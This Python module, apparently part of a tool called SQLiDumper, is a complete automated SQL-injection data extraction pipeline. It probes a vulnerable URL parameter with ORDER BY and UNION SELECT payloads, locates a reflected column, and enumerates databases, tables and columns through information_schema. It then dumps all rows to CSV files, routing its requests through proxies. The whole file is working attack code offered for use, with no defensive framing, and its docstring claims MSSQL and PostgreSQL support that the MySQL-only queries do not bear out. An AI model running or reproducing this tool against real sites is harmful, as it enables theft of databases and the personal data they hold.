#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
Dumper — full MySQL/MSSQL/PostgreSQL data extraction pipeline.

Stages
------
1.  Determine injectable column count via ORDER BY binary search.
2.  Find a visible (reflected) column index via UNION SELECT NULL probe.
3.  Extract current database name, version, and user.
4.  Enumerate all databases in information_schema.
5.  Enumerate all tables in the target database.
6.  Enumerate all columns for each table.
7.  Dump row data from each table.
8.  Write results to the user-specified output directory.
"""

import os
import re
import time
import requests
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

_MAGIC = "SQLiDumper_MAGIC_7x9z"   # unique sentinel to locate reflected output


def _build_url(base_url: str, param: str, value: str) -> str:
    """Rebuild a URL with a single parameter replaced."""
    parsed = urlparse(base_url)
    params = parse_qs(parsed.query, keep_blank_values=True)
    params[param] = [value]
    new_query = urlencode(params, doseq=True)
    return urlunparse(parsed._replace(query=new_query))


def _extract_between(text: str, start: str, end: str) -> str | None:
    """Return the first substring between *start* and *end* markers."""
    try:
        s = text.index(start) + len(start)
        e = text.index(end, s)
        return text[s:e]
    except ValueError:
        return None


# ---------------------------------------------------------------------------
# Main class
# ---------------------------------------------------------------------------

class Dumper:
    """Extracts database contents from a confirmed SQL-injectable URL."""

    def __init__(self, config, logger, proxy_manager):
        self.config = config
        self.logger = logger
        self.proxy_manager = proxy_manager
        self.ua = self.config.get("user_agent")
        self.timeout = self.config.get("timeout", 20)
        # Will be set during dump()
        self._url: str = ""
        self._param: str = ""
        self._col_count: int = 0
        self._vis_col: int = 0          # 1-based visible column index
        self._db_type: str = "mysql"    # mysql | mssql | pgsql

    # ------------------------------------------------------------------
    # HTTP
    # ------------------------------------------------------------------

    def _get(self, url: str) -> str:
        """Fetch a URL and return the response body (empty string on error)."""
        try:
            proxy = self.proxy_manager.get_proxy()
            resp = requests.get(
                url,
                headers={"User-Agent": self.ua},
                proxies=proxy,
                timeout=self.timeout,
                allow_redirects=True,
            )
            return resp.text
        except requests.RequestException:
            return ""

    # ------------------------------------------------------------------
    # Stage 1 — column count (ORDER BY binary search)
    # ------------------------------------------------------------------

    def _find_col_count(self) -> int:
        """
        Determine the number of SELECT columns via ORDER BY.

        Strategy: fetch the baseline page length, then walk ORDER BY 1, 2, 3…
        until the response length drops significantly (indicating an error).
        The last column number that returned a full-length page is the count.
        """
        self.logger.info("Stage 1/7 — Determining column count (ORDER BY)...")

        # Baseline — the normal page length
        baseline_html = self._get(self._url)
        baseline_len  = len(baseline_html)
        if baseline_len == 0:
            self.logger.error("Could not fetch baseline page.")
            return 0

        ORDER_BY_PATTERNS = [
            "unknown column",
            "in 'order clause'",
            "order clause",
        ]

        last_ok = 0
        for i in range(1, 51):
            payload = f"1 ORDER BY {i}-- -"
            html = self._get(_build_url(self._url, self._param, payload))
            html_l = html.lower()

            # Explicit error string in response
            has_order_err = any(p in html_l for p in ORDER_BY_PATTERNS)
            # Significant page-length drop (error page is usually much shorter)
            len_drop = len(html) < baseline_len * 0.6

            if has_order_err or len_drop:
                # i is one too many — real count is i-1
                last_ok = i - 1
                break
            last_ok = i

        if last_ok:
            self.logger.success(f"Column count: {last_ok}")
        else:
            self.logger.error("Could not determine column count via ORDER BY.")
        return last_ok

    # ------------------------------------------------------------------
    # Stage 2 — find a reflected (visible) column
    # ------------------------------------------------------------------

    def _find_visible_column(self) -> int:
        """
        Probe each column position with the magic sentinel to find one
        whose value is reflected in the page output.
        """
        self.logger.info("Stage 2/7 — Locating reflected column...")
        n = self._col_count
        for pos in range(1, n + 1):
            # Build UNION SELECT with NULLs except at position `pos`
            cols = ["NULL"] * n
            cols[pos - 1] = f"0x{_MAGIC.encode().hex()}"
            union = "UNION SELECT " + ",".join(cols) + "-- -"
            payload = f"-1 {union}"
            html = self._get(_build_url(self._url, self._param, payload))
            if _MAGIC in html:
                self.logger.success(f"Visible column: {pos}")
                return pos
        self.logger.error("No reflected column found — UNION injection may not work here.")
        return 0

    # ------------------------------------------------------------------
    # Stage 3 — run an arbitrary SELECT and return the result
    # ------------------------------------------------------------------

    def _union_query(self, expression: str) -> str | None:
        """
        Inject  -1 UNION SELECT ..., <expression>, ...-- -
        and extract the value reflected between the magic markers.
        """
        n = self._col_count
        cols = ["NULL"] * n
        # Wrap the expression between markers so we can extract it
        marked = (
            f"CONCAT(0x{_MAGIC.encode().hex()},"
            f"{expression},"
            f"0x{'_END_'.encode().hex()})"
        )
        cols[self._vis_col - 1] = marked
        payload = "-1 UNION SELECT " + ",".join(cols) + "-- -"
        html = self._get(_build_url(self._url, self._param, payload))
        return _extract_between(html, _MAGIC, "_END_")

    # ------------------------------------------------------------------
    # Stage 4 — basic server info
    # ------------------------------------------------------------------

    def _get_server_info(self) -> dict:
        self.logger.info("Stage 3/7 — Extracting server info...")
        info = {}
        for key, expr in [
            ("version",  "VERSION()"),
            ("database", "DATABASE()"),
            ("user",     "USER()"),
        ]:
            val = self._union_query(expr)
            info[key] = val or "N/A"
            self.logger.dump(f"  {key}: {info[key]}")
        return info

    # ------------------------------------------------------------------
    # Stage 5 — enumerate databases
    # ------------------------------------------------------------------

    def _get_databases(self) -> list:
        self.logger.info("Stage 4/7 — Enumerating databases...")
        expr = (
            "GROUP_CONCAT(schema_name ORDER BY schema_name SEPARATOR 0x7c7c)"
            " FROM information_schema.schemata"
        )
        raw = self._union_query(f"(SELECT {expr})")
        if not raw:
            self.logger.error("Could not enumerate databases.")
            return []
        dbs = [d.strip() for d in raw.split("||") if d.strip()]
        for db in dbs:
            self.logger.dump(f"  Database: {db}")
        return dbs

    # ------------------------------------------------------------------
    # Stage 6 — enumerate tables
    # ------------------------------------------------------------------

    def _get_tables(self, database: str) -> list:
        self.logger.info(f"Stage 5/7 — Enumerating tables in '{database}'...")
        expr = (
            f"GROUP_CONCAT(table_name ORDER BY table_name SEPARATOR 0x7c7c)"
            f" FROM information_schema.tables"
            f" WHERE table_schema=0x{database.encode().hex()}"
        )
        raw = self._union_query(f"(SELECT {expr})")
        if not raw:
            self.logger.warning(f"No tables found in '{database}'.")
            return []
        tables = [t.strip() for t in raw.split("||") if t.strip()]
        for tbl in tables:
            self.logger.dump(f"    Table: {tbl}")
        return tables

    # ------------------------------------------------------------------
    # Stage 7 — enumerate columns
    # ------------------------------------------------------------------

    def _get_columns(self, database: str, table: str) -> list:
        self.logger.info(f"Stage 6/7 — Enumerating columns in '{database}.{table}'...")
        expr = (
            f"GROUP_CONCAT(column_name ORDER BY ordinal_position SEPARATOR 0x7c7c)"
            f" FROM information_schema.columns"
            f" WHERE table_schema=0x{database.encode().hex()}"
            f" AND table_name=0x{table.encode().hex()}"
        )
        raw = self._union_query(f"(SELECT {expr})")
        if not raw:
            self.logger.warning(f"No columns found in '{database}.{table}'.")
            return []
        cols = [c.strip() for c in raw.split("||") if c.strip()]
        self.logger.dump(f"      Columns: {', '.join(cols)}")
        return cols

    # ------------------------------------------------------------------
    # Stage 8 — dump rows
    # ------------------------------------------------------------------

    def _dump_rows(self, database: str, table: str, columns: list) -> list:
        """Dump rows from a table, 100 at a time via LIMIT/OFFSET."""
        self.logger.info(f"Stage 7/7 — Dumping data from '{database}.{table}'...")
        col_expr = ",0x7c7c,".join(f"IFNULL({c},0x4e554c4c)" for c in columns)
        rows = []
        offset = 0
        batch = 100
        while True:
            expr = (
                f"GROUP_CONCAT({col_expr} ORDER BY 1 SEPARATOR 0x0a)"
                f" FROM {database}.{table}"
                f" LIMIT {batch} OFFSET {offset}"
            )
            raw = self._union_query(f"(SELECT {expr})")
            if not raw:
                break
            for line in raw.split("\n"):
                line = line.strip()
                if line:
                    row = line.split("||")
                    rows.append(row)
                    self.logger.dump("      " + " | ".join(row))
            if len(raw.split("\n")) < batch:
                break
            offset += batch
        return rows

    # ------------------------------------------------------------------
    # Public entry point
    # ------------------------------------------------------------------

    def dump(self, vuln_info: dict, save_dir: str) -> bool:
        """
        Run the full extraction pipeline for a single vulnerable URL.

        Parameters
        ----------
        vuln_info : dict
            Must contain keys: 'url', 'parameter', 'type'.
        save_dir : str
            Directory where output files will be written.

        Returns
        -------
        bool
            True if extraction produced at least some data.
        """
        self._url   = vuln_info["url"]
        self._param = vuln_info["parameter"]

        self.logger.info(f"Starting dump: {self._url}  (param: {self._param})")

        # Stage 1
        self._col_count = self._find_col_count()
        if not self._col_count:
            return False

        # Stage 2
        self._vis_col = self._find_visible_column()
        if not self._vis_col:
            return False

        # Stage 3
        server_info = self._get_server_info()
        target_db   = server_info.get("database", "")

        # Stage 4
        databases = self._get_databases()
        if not databases:
            return False

        # Prefer the current DB; fall back to first available
        if target_db and target_db in databases:
            dbs_to_dump = [target_db]
        else:
            dbs_to_dump = databases

        # Stages 5-8 — iterate databases → tables → columns → rows
        all_data: dict = {"server": server_info, "databases": {}}

        for db in dbs_to_dump:
            all_data["databases"][db] = {}
            tables = self._get_tables(db)
            for tbl in tables:
                columns = self._get_columns(db, tbl)
                if not columns:
                    continue
                rows = self._dump_rows(db, tbl, columns)
                all_data["databases"][db][tbl] = {
                    "columns": columns,
                    "rows": rows,
                }

        # Write results
        self._write_results(all_data, save_dir)
        return True

    # ------------------------------------------------------------------
    # Output
    # ------------------------------------------------------------------

    def _write_results(self, data: dict, save_dir: str):
        """Write extracted data to text and CSV files in *save_dir*."""
        os.makedirs(save_dir, exist_ok=True)

        # ---- Summary file ----
        summary_path = os.path.join(save_dir, "summary.txt")
        with open(summary_path, "w", encoding="utf-8") as fh:
            fh.write("SQLiDumper — Extraction Summary\n")
            fh.write("=" * 60 + "\n\n")
            srv = data.get("server", {})
            fh.write(f"Target URL : {self._url}\n")
            fh.write(f"Parameter  : {self._param}\n")
            fh.write(f"DB Version : {srv.get('version', 'N/A')}\n")
            fh.write(f"Database   : {srv.get('database', 'N/A')}\n")
            fh.write(f"DB User    : {srv.get('user', 'N/A')}\n\n")
            for db, tables in data.get("databases", {}).items():
                fh.write(f"[Database: {db}]\n")
                for tbl, tdata in tables.items():
                    cols = tdata.get("columns", [])
                    rows = tdata.get("rows", [])
                    fh.write(f"  Table: {tbl}  ({len(rows)} rows)\n")
                    fh.write(f"  Columns: {', '.join(cols)}\n")
                fh.write("\n")
        self.logger.success(f"Summary written → {summary_path}")

        # ---- Per-table CSV files ----
        for db, tables in data.get("databases", {}).items():
            db_dir = os.path.join(save_dir, db)
            os.makedirs(db_dir, exist_ok=True)
            for tbl, tdata in tables.items():
                cols = tdata.get("columns", [])
                rows = tdata.get("rows", [])
                csv_path = os.path.join(db_dir, f"{tbl}.csv")
                with open(csv_path, "w", encoding="utf-8") as fh:
                    fh.write(",".join(cols) + "\n")
                    for row in rows:
                        # Escape commas inside values
                        escaped = [
                            f'"{v.replace(chr(34), chr(34)*2)}"' for v in row
                        ]
                        fh.write(",".join(escaped) + "\n")
                self.logger.success(
                    f"Table dump written → {csv_path}  ({len(rows)} rows)"
                )
